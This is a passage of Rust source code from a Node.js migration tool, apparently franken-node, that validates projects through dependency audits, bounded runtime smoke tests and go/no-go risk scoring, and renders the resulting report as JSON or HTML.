const MIGRATION_SMOKE_MAX_STREAM_BYTES: u64 = 16 * 1024 * 1024;

#[cfg(not(target_os = "linux"))]
fn read_to_end(reader: impl Read) -> io::Result<Vec<u8>> {
    let mut output = Vec::new();
    reader
        .take(MIGRATION_SMOKE_MAX_STREAM_BYTES + 1)
        .read_to_end(&mut output)?;
    if u64::try_from(output.len()).unwrap_or(u64::MAX) > MIGRATION_SMOKE_MAX_STREAM_BYTES {
        return Err(io::Error::new(
            io::ErrorKind::InvalidData,
            format!("runtime smoke output exceeds {MIGRATION_SMOKE_MAX_STREAM_BYTES} bytes"),
        ));
    }
    Ok(output)
}

#[cfg(all(test, not(target_os = "linux")))]
mod migration_smoke_output_tests {
    use super::*;

    #[test]
    fn empty_output_is_preserved() {
        assert!(read_to_end(io::empty()).expect("empty stream").is_empty());
    }

    #[test]
    fn binary_output_and_trailing_newlines_are_preserved() {
        let bytes = [0, 0xff, b'a', b'\n', b'\n'];
        assert_eq!(read_to_end(bytes.as_slice()).expect("binary output"), bytes);
    }

    #[test]
    fn exact_output_cap_is_allowed() {
        let bytes = read_to_end(io::repeat(b'x').take(MIGRATION_SMOKE_MAX_STREAM_BYTES))
            .expect("exact cap");
        assert_eq!(
            u64::try_from(bytes.len()).expect("bounded length"),
            MIGRATION_SMOKE_MAX_STREAM_BYTES
        );
    }

    #[test]
    fn one_byte_over_output_cap_is_an_error_not_truncated_success() {
        let reader = io::repeat(b'x').take(MIGRATION_SMOKE_MAX_STREAM_BYTES + 1);
        let error = read_to_end(reader).expect_err("overflow must fail");
        assert_eq!(error.kind(), io::ErrorKind::InvalidData);
        assert!(error.to_string().contains("runtime smoke output exceeds"));
    }

    #[test]
    fn both_pipe_collectors_propagate_output_overflow() {
        for label in ["stdout", "stderr"] {
            let reader = spawn_pipe_reader(
                io::repeat(b'x').take(MIGRATION_SMOKE_MAX_STREAM_BYTES + 1),
                label,
            );
            let error = collect_pipe_reader(reader, Duration::from_secs(5))
                .expect_err("a truncated pipe cannot become evidence");
            let message = error.to_string();
            assert!(message.contains(label), "{message}");
            assert!(message.contains("output exceeds"), "{message}");
        }
    }

    #[cfg(unix)]
    #[test]
    fn native_supervisor_timeout_remains_bounded_with_inherited_pipes() {
        // Exercise the supervisor directly. The old CLI regression depended
        // on falling back to Node after native failure, which is now forbidden.
        let mut command = Command::new("/bin/sh");
        command.args(["-c", "(/bin/sleep 60 >&1 2>&2) & wait"]);
        let started = Instant::now();
        let error = run_command_with_timeout(&mut command, Duration::from_millis(200))
            .expect_err("inherited-pipe subprocess must time out");
        let message = error.to_string();
        assert!(message.contains("timed out after"), "{message}");
        assert!(!message.contains("termination failed"), "{message}");
        assert!(started.elapsed() < Duration::from_secs(5));
    }
}

#[cfg(not(target_os = "linux"))]
fn collect_runtime_smoke_output(
    stdout_reader: RuntimeSmokePipeReader,
    stderr_reader: RuntimeSmokePipeReader,
    timeout: Duration,
) -> anyhow::Result<(Vec<u8>, Vec<u8>)> {
    let stdout = collect_pipe_reader(stdout_reader, timeout)?;
    let stderr = collect_pipe_reader(stderr_reader, timeout)?;
    Ok((stdout, stderr))
}

#[cfg(not(target_os = "linux"))]
fn collect_pipe_reader(
    reader: RuntimeSmokePipeReader,
    timeout: Duration,
) -> anyhow::Result<Vec<u8>> {
    match reader.receiver.recv_timeout(timeout) {
        Ok(Ok(output)) => Ok(output),
        Ok(Err(err)) => Err(anyhow::anyhow!(
            "failed reading runtime smoke {}: {err}",
            reader.label
        )),
        Err(mpsc::RecvTimeoutError::Timeout) => Err(anyhow::anyhow!(
            "runtime smoke {} pipe did not close within {}ms",
            reader.label,
            timeout.as_millis()
        )),
        Err(mpsc::RecvTimeoutError::Disconnected) => Err(anyhow::anyhow!(
            "runtime smoke {} reader terminated without output",
            reader.label
        )),
    }
}

#[cfg(not(target_os = "linux"))]
fn terminate_runtime_smoke_process_tree(child: &mut Child) -> Result<(), anyhow::Error> {
    #[cfg(unix)]
    terminate_runtime_smoke_process_group(child.id())?;

    child
        .kill()
        .map_err(|err| anyhow::anyhow!("failed to kill runtime smoke process: {err}"))?;
    child
        .wait()
        .map_err(|err| anyhow::anyhow!("failed to wait for runtime smoke process: {err}"))?;
    Ok(())
}

#[cfg(all(unix, not(target_os = "linux")))]
fn terminate_runtime_smoke_process_group(pid: u32) -> Result<(), std::io::Error> {
    signal_runtime_smoke_process_group(pid, "-TERM")?;
    thread::sleep(MIGRATION_RUNTIME_PROCESS_KILL_GRACE);
    signal_runtime_smoke_process_group(pid, "-KILL")?;
    Ok(())
}

#[cfg(all(unix, not(target_os = "linux")))]
fn signal_runtime_smoke_process_group(pid: u32, signal: &str) -> Result<(), std::io::Error> {
    let process_group = format!("-{pid}");
    let status = Command::new("kill")
        .arg(signal)
        .arg("--")
        .arg(process_group)
        .stdin(Stdio::null())
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .status()?;

    if !status.success() {
        return Err(std::io::Error::other(format!(
            "kill command failed with signal {signal} for process group {pid}: exit code {}",
            status.code().unwrap_or(-1)
        )));
    }
    Ok(())
}

fn verify_runtime_smoke_receipt_round_trip(
    receipt: &MigrationRuntimeSmokeReceipt,
) -> anyhow::Result<()> {
    let encoded = serde_json::to_vec(receipt)
        .map_err(|err| anyhow::anyhow!("failed serializing runtime smoke receipt: {err}"))?;
    let decoded: MigrationRuntimeSmokeReceipt = serde_json::from_slice(&encoded)
        .map_err(|err| anyhow::anyhow!("failed parsing runtime smoke receipt: {err}"))?;
    if decoded != *receipt {
        anyhow::bail!("runtime smoke receipt changed across JSON round-trip");
    }
    Ok(())
}

fn migration_runtime_smoke_output_sha256_hex(stream_field: &'static [u8], bytes: &[u8]) -> String {
    smoke_sequence::stream_sha256(stream_field, bytes)
}

#[must_use]
pub fn migration_runtime_smoke_stdout_sha256_hex(bytes: &[u8]) -> String {
    migration_runtime_smoke_output_sha256_hex(MIGRATION_RUNTIME_SMOKE_STDOUT_FIELD, bytes)
}

#[must_use]
pub fn migration_runtime_smoke_stderr_sha256_hex(bytes: &[u8]) -> String {
    migration_runtime_smoke_output_sha256_hex(MIGRATION_RUNTIME_SMOKE_STDERR_FIELD, bytes)
}

fn update_sha256_len_prefixed(hasher: &mut Sha256, bytes: &[u8]) {
    let len = u64::try_from(bytes.len()).unwrap_or(u64::MAX);
    hasher.update(len.to_le_bytes());
    hasher.update(bytes);
}

#[cfg(target_os = "linux")]
fn select_admitted_runtime_project(
    project_path: &Path,
    audit: &MigrationAuditReport,
) -> anyhow::Result<(PathBuf, Vec<dependency_admission::MetadataInput>)> {
    let admission = audit.dependency_admission.as_ref().ok_or_else(|| {
        anyhow::anyhow!("runtime validation requires complete audited dependency metadata")
    })?;
    anyhow::ensure!(
        audit.dependency_admission_error.is_none() && !admission.requires_review(),
        "runtime validation dependency metadata requires review"
    );
    audited_runtime_project(project_path, admission)
}

#[cfg(target_os = "linux")]
fn audited_runtime_project(
    project_path: &Path,
    admission: &dependency_admission::DependencyAdmission,
) -> anyhow::Result<(PathBuf, Vec<dependency_admission::MetadataInput>)> {
    let project = project_path.canonicalize()?;
    let manifest = select_smoke_package_manifest(&project)?;
    let manifest =
        canonicalize_project_package_manifest_path(&project, &manifest, "runtime validation")?;
    let package_root = manifest
        .parent()
        .ok_or_else(|| anyhow::anyhow!("runtime validation package has no parent directory"))?
        .to_path_buf();
    let prefix = package_root.strip_prefix(&project)?;
    let inputs =
        admission
            .inputs
            .iter()
            .map(|input| {
                let path = Path::new(&input.path).strip_prefix(prefix).map_err(|error| {
                anyhow::anyhow!(
                    "selected runtime project differs from the dependency audit: {}: {error}",
                    input.path
                )
            })?;
                let path = path.to_str().ok_or_else(|| {
                    anyhow::anyhow!("audited dependency metadata path is not valid UTF-8")
                })?;
                Ok(dependency_admission::MetadataInput {
                    path: path.to_string(),
                    bytes: input.bytes,
                    sha256: input.sha256.clone(),
                })
            })
            .collect::<anyhow::Result<Vec<_>>>()?;
    Ok((package_root, inputs))
}

/// The original metadata hashes remain the authority for the subsequent runtime
/// capture. Installed-only manifests in the report describe this assessment and
/// must never replace the original list of audited inputs.
#[cfg(target_os = "linux")]
fn assess_runtime_omissions(
    project_path: &Path,
    audit: &mut ProjectAudit,
) -> Option<(PathBuf, Vec<dependency_admission::MetadataInput>)> {
    let metadata = audit.dependency_admission.as_ref()?;
    // This only decides whether another capture is worth attempting. The
    // inspector checks the lock pin, installed routes and physical absence.
    if audit.dependency_admission_error.is_some()
        || audit
            .findings
            .iter()
            .any(|finding| finding.severity == MigrationSeverity::High)
        || metadata.findings.is_empty()
        || metadata.findings.len() > MAX_TOTAL_FINDINGS.saturating_sub(audit.findings.len())
        || !metadata.findings.iter().all(|finding| {
            finding.package_path.is_some()
                && matches!(finding.code.as_str(), "native_addon" | "install_script")
        })
    {
        return None;
    }
    let assessment = (|| -> anyhow::Result<_> {
        let project = project_path.canonicalize()?;
        let (root, expected) = audited_runtime_project(&project, metadata)?;
        let deadline = Instant::now() + Duration::from_secs(30);
        let mut installed =
            validation_suite::inspect_captured_dependency_inputs(&root, &expected, deadline)?;
        prefix_dependency_paths(&mut installed, &relative_display(&project, &root));
        Ok((root, expected, installed))
    })();
    match assessment {
        Ok((root, expected, installed))
            if installed.installation_checked
                && !installed.omitted_optional_dependencies.is_empty() =>
        {
            audit.dependency_admission = Some(installed);
            Some((root, expected))
        }
        Err(error) => {
            audit.dependency_admission_error =
                Some(format!("runtime installation capture failed: {error:#}"));
            None
        }
        Ok(_) => None,
    }
}

pub fn run_validate(
    project_path: &Path,
    options: MigrationValidationOptions<'_>,
) -> anyhow::Result<MigrationValidateReport> {
    run_validate_with_npm_script_hooks(project_path, options, false)
}

/// Permit declared pre/post commands only when validation selects native smoke.
pub fn run_validate_with_npm_script_hooks(
    project_path: &Path,
    options: MigrationValidationOptions<'_>,
    include_hooks: bool,
) -> anyhow::Result<MigrationValidateReport> {
    let audit = collect_project_audit(project_path, None)?;
    validate_with_audit(project_path, options, audit, include_hooks)
}

/// The checked-rewrite caller owns an immutable captured stage. Its static
/// prerequisites include a fresh complete installation assessment; a caller
/// cannot supply or deserialize a dependency report to authorize execution.
#[cfg(target_os = "linux")]
#[doc(hidden)]
pub fn run_validate_staged(
    project_path: &Path,
    deadline: std::time::Instant,
) -> anyhow::Result<MigrationValidateReport> {
    let audit = collect_project_audit(project_path, Some(deadline))?;
    validate_with_audit(
        project_path,
        MigrationValidationOptions {
            static_only: true,
            ..Default::default()
        },
        audit,
        false,
    )
}

fn validate_with_audit(
    project_path: &Path,
    options: MigrationValidationOptions<'_>,
    audit: ProjectAudit,
    include_hooks: bool,
) -> anyhow::Result<MigrationValidateReport> {
    #[cfg(target_os = "linux")]
    let (audit, assessed_project) = {
        let mut audit = audit;
        let project = if options.static_only {
            None
        } else {
            assess_runtime_omissions(project_path, &mut audit)
        };
        (audit, project)
    };
    let audit = audit.into_report(project_path)?;
    #[cfg(target_os = "linux")]
    let select_project = || match assessed_project {
        Some(project) => Ok(project),
        None => select_admitted_runtime_project(project_path, &audit),
    };
    let blocking_findings = audit
        .findings
        .iter()
        .filter(|finding| matches!(finding.severity, MigrationSeverity::High))
        .cloned()
        .collect::<Vec<_>>();
    let warning_findings = audit
        .findings
        .iter()
        .filter(|finding| matches!(finding.severity, MigrationSeverity::Medium))
        .cloned()
        .collect::<Vec<_>>();

    let mut checks = Vec::new();
    checks.push(MigrationValidationCheck {
        id: "mig-validate-001".to_string(),
        passed: audit.summary.package_manifests > 0,
        message: format!(
            "package manifests detected: {}",
            audit.summary.package_manifests
        ),
        remediation: Some(
            "Ensure at least one package.json is present before validation.".to_string(),
        ),
    });
    checks.push(MigrationValidationCheck {
        id: "mig-validate-002".to_string(),
        passed: !audit.summary.lockfiles.is_empty(),
        message: format!("lockfiles detected: {}", audit.summary.lockfiles.len()),
        remediation: Some(
            "Commit a lockfile (package-lock.json, pnpm-lock.yaml, yarn.lock, or bun.lockb)."
                .to_string(),
        ),
    });
    checks.push(MigrationValidationCheck {
        id: "mig-validate-003".to_string(),
        passed: audit.summary.risky_scripts == 0,
        message: format!(
            "risky install/build scripts: {}",
            audit.summary.risky_scripts
        ),
        remediation: Some(
            "Remove or harden risky install/build hooks before migration rollout.".to_string(),
        ),
    });
    checks.push(MigrationValidationCheck {
        id: "mig-validate-004".to_string(),
        passed: blocking_findings.is_empty(),
        message: format!("high-severity audit findings: {}", blocking_findings.len()),
        remediation: Some(
            "Resolve all high-severity migrate audit findings before validation can pass."
                .to_string(),
        ),
    });
    #[cfg(target_os = "linux")]
    let mut test_suite = None;
    #[cfg(target_os = "linux")]
    let mut lockstep_suite = None;
    let mut runtime_smoke = None;
    // Static-only never starts guest code. On Linux, an existing test inventory
    // upgrades runtime validation to complete differential suite execution.
    // Only an absent inventory selects the bounded native smoke plan;
    // suite errors and failures may NEVER fall back to a smoke PASS.
    if !options.static_only {
        if !checks.iter().all(|check| check.passed) {
            checks.push(if options.require_lockstep_validation {
                MigrationValidationCheck {
                    id: "mig-validate-005".into(),
                    passed: false,
                    message: "required lockstep skipped because static validation checks failed"
                        .into(),
                    remediation: Some(
                        "Resolve the static findings before executing Node, Bun and native validation."
                            .into(),
                    ),
                }
            } else {
                runtime_smoke_prerequisite_failure_check()
            });
        } else if options.require_lockstep_validation {
            #[cfg(target_os = "linux")]
            match select_project().and_then(|(root, inputs)| {
                validation_suite::run_product_if_present_with_dependency_inputs(
                    &root,
                    &inputs,
                    options.bun_executable,
                )
            }) {
                Ok(Some(report)) => {
                    checks.push(MigrationValidationCheck {
                        id: "mig-validate-005".into(),
                        passed: report.verdict == "PASS",
                        message: format!(
                            "required Node/Bun/native lockstep: verdict={} total={} passed={} failed={} errored={} skipped={} input_sha256={}",
                            report.verdict, report.total_tests, report.passed, report.failed,
                            report.errored, report.skipped, report.input_sha256
                        ),
                        remediation: Some(
                            "Inspect lockstep_suite for reference disagreement, native divergences and workspace effects; this is captured test validation, not release certification."
                                .into(),
                        ),
                    });
                    lockstep_suite = Some(report);
                }
                Ok(None) => checks.push(MigrationValidationCheck {
                    id: "mig-validate-005".into(),
                    passed: false,
                    message: "required lockstep has no captured test inventory; single-runtime smoke cannot satisfy the migration policy".into(),
                    remediation: Some(
                        "Add *.test.js/*.spec.js tests, or .franken-node/migration-tests.json with schema_version=franken-node/migration-tests/v1 and a nonempty tests array selecting project-relative entrypoints. Use --static-only for inspection without runtime validation."
                            .into(),
                    ),
                }),
                Err(error) => checks.push(MigrationValidationCheck {
                    id: "mig-validate-005".into(),
                    passed: false,
                    message: format!("required Node/Bun/native lockstep failed: {error:#}"),
                    remediation: Some(
                        "Provide admitted project inputs and distinct trusted Node, Bun and franken-node executables outside the project; select Bun with --bun-bin or an absolute PATH entry. Required lockstep never falls back to a pair or smoke PASS."
                            .into(),
                    ),
                }),
            }
            #[cfg(not(target_os = "linux"))]
            checks.push(MigrationValidationCheck {
                id: "mig-validate-005".into(),
                passed: false,
                message: "required Node/Bun/native captured lockstep is currently supported on Linux only".into(),
                remediation: Some(
                    "Run required runtime validation on Linux; --static-only remains available for inspection."
                        .into(),
                ),
            });
        } else {
            #[cfg(target_os = "linux")]
            match select_project().and_then(
                |(root, inputs)| {
                    validation_suite::run_if_present_with_dependency_inputs(&root, &inputs)
                        .map(|suite| (root, inputs, suite))
                },
            ) {
                Ok((_, _, Some(report))) => {
                    checks.push(MigrationValidationCheck {
                        id: "mig-validate-005".into(),
                        passed: report.verdict == "PASS",
                        message: format!(
                            "native differential test suite: verdict={} total={} passed={} failed={} errored={} skipped={} input_sha256={}",
                            report.verdict, report.total_tests, report.passed, report.failed,
                            report.errored, report.skipped, report.input_sha256
                        ),
                        remediation: Some(
                            "Inspect test_suite case evidence; passing captured tests is not release certification or filesystem-effect equivalence.".into()
                        ),
                    });
                    test_suite = Some(report);
                }
                Ok((root, inputs, None)) => {
                    let result = (|| {
                        // Plan every command before staging or launching any
                        // guest. Future targets retain original operator scopes.
                        let original_plan = select_migration_runtime_smoke_plan_with_hooks(
                            &root, include_hooks,
                        )?;
                        let original = crate::runtime::safe_mode::AdmittedSafeModeProject::capture(
                            &original_plan.project_root,
                        )?;
                        let directories = original_plan.scope_directories()?;
                        let control = || -> anyhow::Result<()> {
                            original.enforce_reference_execution()?;
                            for directory in &directories {
                                original.enforce_relative_execution_scope(directory)?;
                            }
                            Ok(())
                        };
                        control()?;
                        validation_suite::with_captured_dependency_inputs_until(&root, &inputs, |staged, deadline| {
                            let plan = select_migration_runtime_smoke_plan_with_hooks(
                                staged, include_hooks,
                            )?;
                            let executable = crate::resolve_product_cli_executable()
                                .map_err(|error| anyhow::anyhow!("failed locating native migration smoke executable: {error}"))?;
                            execute_migration_runtime_smoke_plan_guarded(&executable, &plan,
                                Some(&control), Some(&original), deadline)
                        })
                    })();
                    runtime_smoke = result.as_ref().ok().cloned();
                    checks.push(runtime_smoke_result_check(result));
                }
                Err(error) => checks.push(MigrationValidationCheck {
                    id: "mig-validate-005".into(),
                    passed: false,
                    message: format!("native differential validation failed: {error:#}"),
                    remediation: Some(
                        "Provide readable bounded project inputs and a real Node reference outside the project; no smoke or reference-success fallback is allowed.".into()
                    ),
                }),
            }
            #[cfg(not(target_os = "linux"))]
            {
                let result = execute_migration_runtime_smoke(project_path, include_hooks);
                runtime_smoke = result.as_ref().ok().cloned();
                checks.push(runtime_smoke_result_check(result));
            }
        }
    }

    #[cfg(target_os = "linux")]
    let lockstep_performed = lockstep_suite.as_ref().is_some_and(|report| {
        report.total_tests > 0
            && report.cases.len() == report.total_tests
            && report
                .cases
                .iter()
                .all(|case| case.node.is_some() && case.bun.is_some() && case.native.is_some())
    });
    #[cfg(not(target_os = "linux"))]
    let lockstep_performed = false;

    let status = if checks.iter().all(|check| check.passed) {
        MigrationValidateStatus::Pass
    } else {
        MigrationValidateStatus::Fail
    };

    Ok(MigrationValidateReport {
        schema_version: "1.0.0".to_string(),
        project_path: project_path.to_string_lossy().replace('\\', "/"),
        generated_at_utc: chrono::Utc::now().to_rfc3339(),
        status,
        validation_scope: if options.static_only {
            "static"
        } else {
            "runtime"
        }
        .into(),
        lockstep_required: options.require_lockstep_validation,
        lockstep_performed,
        checks,
        blocking_findings,
        warning_findings,
        runtime_smoke,
        #[cfg(target_os = "linux")]
        dependency_admission: audit.dependency_admission,
        #[cfg(target_os = "linux")]
        dependency_admission_error: audit.dependency_admission_error,
        #[cfg(target_os = "linux")]
        test_suite,
        #[cfg(target_os = "linux")]
        lockstep_suite,
    })
}

pub fn run_one_command_report(
    project_path: &Path,
    options: MigrationValidationOptions<'_>,
) -> anyhow::Result<OneCommandMigrationReport> {
    run_one_command_report_with_npm_script_hooks(project_path, options, false)
}

/// Use the same native smoke hook policy as the standalone validation command.
pub fn run_one_command_report_with_npm_script_hooks(
    project_path: &Path,
    options: MigrationValidationOptions<'_>,
    include_hooks: bool,
) -> anyhow::Result<OneCommandMigrationReport> {
    let mut scanner = builtin_inventory::Scanner::default();
    let rewrite_suggestions = run_rewrite_with_inventory(project_path, false, Some(&mut scanner))?;
    // Both sections start from one audit. The diagnostic section retains all
    // metadata findings even if runtime validation proves an optional omission.
    let project = collect_project_audit(project_path, None)?;
    let audit = project.clone().into_report(project_path)?;
    let validation = validate_with_audit(project_path, options, project, include_hooks)?;
    Ok(build_one_command_report(
        project_path,
        audit,
        rewrite_suggestions,
        validation,
        scanner.report,
    ))
}

fn build_one_command_report(
    project_path: &Path,
    audit: MigrationAuditReport,
    rewrite_suggestions: MigrationRewriteReport,
    validation: MigrationValidateReport,
    builtin_inventory: BuiltinInventory,
) -> OneCommandMigrationReport {
    let risk_assessment = build_migration_report_risk_assessment(&audit, &rewrite_suggestions);
    let blocking_validation_checks = validation
        .checks
        .iter()
        .filter(|check| !check.passed)
        .count();
    let go_no_go =
        migration_report_go_no_go(&risk_assessment, validation.runtime_validation_passed())
            .to_string();
    let confidence =
        build_migration_report_confidence(&risk_assessment, validation.runtime_validation_passed());
    let executive_summary = MigrationReportExecutiveSummary {
        recommendation: if validation.validation_scope == "static" && validation.is_pass() {
            "Static inspection passed. Execute the required runtime validation before rollout."
                .into()
        } else {
            migration_report_recommendation(&go_no_go).to_string()
        },
        go_no_go,
        risk_score: risk_assessment.risk_score,
        confidence_score: confidence.score,
        high_findings: risk_assessment.high_findings,
        blocking_validation_checks,
    };
    let api_inventory = MigrationReportApiInventory {
        files_scanned: audit.summary.files_scanned,
        js_files: audit.summary.js_files,
        ts_files: audit.summary.ts_files,
        package_manifests: audit.summary.package_manifests,
        lockfiles: audit.summary.lockfiles.clone(),
        builtin_inventory: Some(builtin_inventory),
    };
    let rollout_plan =
        build_migration_report_rollout_plan(&risk_assessment, &rewrite_suggestions, &validation);

    OneCommandMigrationReport {
        schema_version: "franken-node/migrate-report/v1".to_string(),
        project_path: project_path.to_string_lossy().replace('\\', "/"),
        generated_at_utc: chrono::Utc::now().to_rfc3339(),
        executive_summary,
        api_inventory,
        risk_assessment,
        rewrite_suggestions,
        validation,
        rollout_plan,
        confidence,
        audit,
    }
}

fn build_migration_report_risk_assessment(
    audit: &MigrationAuditReport,
    rewrite: &MigrationRewriteReport,
) -> MigrationReportRiskAssessment {
    let mut high_findings = 0_usize;
    let mut medium_findings = 0_usize;
    let mut low_findings = 0_usize;
    let mut info_findings = 0_usize;
    for finding in &audit.findings {
        match finding.severity {
            MigrationSeverity::High => high_findings = high_findings.saturating_add(1),
            MigrationSeverity::Medium => medium_findings = medium_findings.saturating_add(1),
            MigrationSeverity::Low => low_findings = low_findings.saturating_add(1),
            MigrationSeverity::Info => info_findings = info_findings.saturating_add(1),
        }
    }
    let penalty = high_findings
        .saturating_mul(30)
        .saturating_add(medium_findings.saturating_mul(15))
        .saturating_add(low_findings.saturating_mul(5))
        .saturating_add(info_findings)
        .saturating_add(rewrite.manual_review_items.saturating_mul(10));

    MigrationReportRiskAssessment {
        risk_score: bounded_percent_score(penalty),
        high_findings,
        medium_findings,
        low_findings,
        info_findings,
        manual_review_items: rewrite.manual_review_items,
    }
}

fn bounded_percent_score(value: usize) -> u8 {
    u8::try_from(value.min(100)).unwrap_or(100)
}

fn migration_report_go_no_go(
    risk: &MigrationReportRiskAssessment,
    validation_passed: bool,
) -> &'static str {
    if risk.high_findings > 0 || !validation_passed {
        "no_go"
    } else if risk.medium_findings > 0 || risk.manual_review_items > 0 {
        "review"
    } else {
        "go"
    }
}

fn migration_report_recommendation(go_no_go: &str) -> &'static str {
    match go_no_go {
        "go" => "Proceed with staged rollout after preserving rollback evidence.",
        "review" => "Resolve manual-review items before default rollout.",
        _ => {
            "Do not roll out until blocking validation checks and high-severity findings are resolved."
        }
    }
}

fn build_migration_report_confidence(
    risk: &MigrationReportRiskAssessment,
    validation_passed: bool,
) -> MigrationReportConfidence {
    let validation_penalty = if validation_passed { 0 } else { 20 };
    let confidence_score = 100_u8.saturating_sub(bounded_percent_score(
        usize::from(risk.risk_score)
            .saturating_div(2)
            .saturating_add(validation_penalty),
    ));
    let uncertainty_band = if risk.high_findings > 0 || !validation_passed {
        "high"
    } else if risk.medium_findings > 0 || risk.manual_review_items > 0 {
        "medium"
    } else {
        "low"
    };
    let mut factors = Vec::new();
    push_bounded(
        &mut factors,
        format!("high_findings={}", risk.high_findings),
        16,
    );
    push_bounded(
        &mut factors,
        format!("medium_findings={}", risk.medium_findings),
        16,
    );
    push_bounded(
        &mut factors,
        format!("manual_review_items={}", risk.manual_review_items),
        16,
    );
    push_bounded(
        &mut factors,
        format!("validation_passed={validation_passed}"),
        16,
    );

    MigrationReportConfidence {
        score: confidence_score,
        uncertainty_band: uncertainty_band.to_string(),
        factors,
    }
}

fn build_migration_report_rollout_plan(
    risk: &MigrationReportRiskAssessment,
    rewrite: &MigrationRewriteReport,
    validation: &MigrationValidateReport,
) -> MigrationReportRolloutPlan {
    let go_no_go = migration_report_go_no_go(risk, validation.runtime_validation_passed());
    let rewrite_status = if rewrite.rewrites_planned == 0 {
        "no_changes"
    } else if rewrite.manual_review_items > 0 {
        "review_required"
    } else {
        "ready"
    };
    let rollout_status = match go_no_go {
        "go" => "ready",
        "review" => "manual_review",
        _ => "blocked",
    };
    MigrationReportRolloutPlan {
        phases: vec![
            MigrationReportRolloutPhase {
                name: "audit".to_string(),
                status: "completed".to_string(),
                gate: format!(
                    "{} high findings, {} medium findings",
                    risk.high_findings, risk.medium_findings
                ),
                evidence_refs: vec!["audit.findings".to_string(), "api_inventory".to_string()],
            },
            MigrationReportRolloutPhase {
                name: "rewrite".to_string(),
                status: rewrite_status.to_string(),
                gate: format!(
                    "{} rewrites planned, {} manual review items",
                    rewrite.rewrites_planned, rewrite.manual_review_items
                ),
                evidence_refs: vec!["rewrite_suggestions.entries".to_string()],
            },
            MigrationReportRolloutPhase {
                name: "validate".to_string(),
                status: if validation.is_pass() { "pass" } else { "fail" }.to_string(),
                gate: format!(
                    "{} validation checks; scope={}; lockstep_required={}; lockstep_performed={}; release_certification=false",
                    validation.checks.len(),
                    validation.validation_scope,
                    validation.lockstep_required,
                    validation.lockstep_performed
                ),
                evidence_refs: vec!["validation.checks".to_string()],
            },
            MigrationReportRolloutPhase {
                name: "rollout".to_string(),
                status: rollout_status.to_string(),
                gate: migration_report_recommendation(go_no_go).to_string(),
                evidence_refs: vec![
                    "executive_summary".to_string(),
                    "confidence".to_string(),
                    "rollout_plan".to_string(),
                ],
            },
        ],
    }
}

pub fn render_one_command_report(
    report: &OneCommandMigrationReport,
    format: OneCommandMigrationReportFormat,
) -> anyhow::Result<String> {
    match format {
        OneCommandMigrationReportFormat::Json => serde_json::to_string_pretty(report)
            .map_err(|err| anyhow::anyhow!("failed to serialize migrate-report JSON: {err}")),
        OneCommandMigrationReportFormat::Html => Ok(render_one_command_report_html(report)),
    }
}

fn render_one_command_report_html(report: &OneCommandMigrationReport) -> String {
    let mut output = String::new();
    let _ = writeln!(
        &mut output,
        "<!doctype html><html><head><meta charset=\"utf-8\"><title>franken-node migration report</title></head><body>"
    );
    let _ = writeln!(
        &mut output,
        "<h1>franken-node migration report</h1><p><strong>Target:</strong> {}</p>",
        escape_html(&report.project_path)
    );
    let _ = writeln!(
        &mut output,
        "<section id=\"executive-summary\"><h2>Executive Summary</h2><p>go_no_go={} risk_score={} confidence_score={}</p><p>{}</p></section>",
        escape_html(&report.executive_summary.go_no_go),
        report.executive_summary.risk_score,
        report.executive_summary.confidence_score,
        escape_html(&report.executive_summary.recommendation)
    );
    let _ = writeln!(
        &mut output,
        "<section id=\"api-inventory\"><h2>API Inventory</h2><p>files={} js={} ts={} package_manifests={} lockfiles={}</p>",
        report.api_inventory.files_scanned,
        report.api_inventory.js_files,
        report.api_inventory.ts_files,
        report.api_inventory.package_manifests,
        escape_html(&report.api_inventory.lockfiles.join(", "))
    );
    if let Some(inventory) = &report.api_inventory.builtin_inventory {
        let _ = writeln!(
            &mut output,
            "<h3>Node builtin source references</h3><p>Parsed {} source files. Unreadable: {}. Unparsed: {}. Skipped for scan limits: {}. Unresolved requests: {}.</p><ul>",
            inventory.parsed_files,
            inventory.unreadable_files,
            inventory.unparsed_files,
            inventory.budget_skipped_files,
            inventory.unresolved_requests
        );
        for (module, usage) in &inventory.modules {
            let _ = writeln!(
                &mut output,
                "<li>{}: {} source file(s) (examples: {})</li>",
                escape_html(module),
                usage.source_files,
                escape_html(&usage.example_paths.join(", "))
            );
        }
        let _ = writeln!(&mut output, "</ul>");
    }
    let _ = writeln!(&mut output, "</section>");
    let _ = writeln!(
        &mut output,
        "<section id=\"risk-assessment\"><h2>Risk Assessment</h2><p>high={} medium={} low={} info={} manual_review_items={}</p></section>",
        report.risk_assessment.high_findings,
        report.risk_assessment.medium_findings,
        report.risk_assessment.low_findings,
        report.risk_assessment.info_findings,
        report.risk_assessment.manual_review_items
    );
    let _ = writeln!(
        &mut output,
        "<section id=\"rewrite-suggestions\"><h2>Rewrite Suggestions</h2><p>planned={} applied={} manual_review_items={}</p><ul>",
        report.rewrite_suggestions.rewrites_planned,
        report.rewrite_suggestions.rewrites_applied,
        report.rewrite_suggestions.manual_review_items
    );
    for entry in &report.rewrite_suggestions.entries {
        let _ = writeln!(
            &mut output,
            "<li>{}: {} {}</li>",
            escape_html(&entry.id),
            escape_html(&format!("{:?}", entry.action)),
            escape_html(&entry.detail)
        );
    }
    let _ = writeln!(&mut output, "</ul></section>");
    let _ = writeln!(
        &mut output,
        "<section id=\"validation\"><h2>Validation</h2><p>status={:?}; scope={}; lockstep_required={}; lockstep_performed={}; release_certification=false</p><ul>",
        report.validation.status,
        escape_html(&report.validation.validation_scope),
        report.validation.lockstep_required,
        report.validation.lockstep_performed,
    );
    for check in &report.validation.checks {
        let _ = writeln!(
            &mut output,
            "<li>{}: {} {}</li>",
            escape_html(&check.id),
            if check.passed { "PASS" } else { "FAIL" },
            escape_html(&check.message)
        );
    }
    let _ = writeln!(&mut output, "</ul></section>");
    let _ = writeln!(
        &mut output,
        "<section id=\"rollout-plan\"><h2>Rollout Plan</h2><ol>"
    );
    for phase in &report.rollout_plan.phases {
        let _ = writeln!(
            &mut output,
            "<li><strong>{}</strong>: status={} gate={}</li>",
            escape_html(&phase.name),
            escape_html(&phase.status),
            escape_html(&phase.gate)
        );
    }
    let _ = writeln!(
        &mut output,
        "</ol></section><section id=\"confidence\"><h2>Confidence</h2><p>score={} uncertainty_band={}</p></section></body></html>",
        report.confidence.score,
        escape_html(&report.confidence.uncertainty_band)
    );
    output
}

fn escape_html(value: &str) -> String {
    let mut escaped = String::with_capacity(value.len());
    for ch in value.chars() {
        match ch {
            '&' => escaped.push_str("&amp;"),
            '<' => escaped.push_str("&lt;"),
            '>' => escaped.push_str("&gt;"),
            '"' => escaped.push_str("&quot;"),
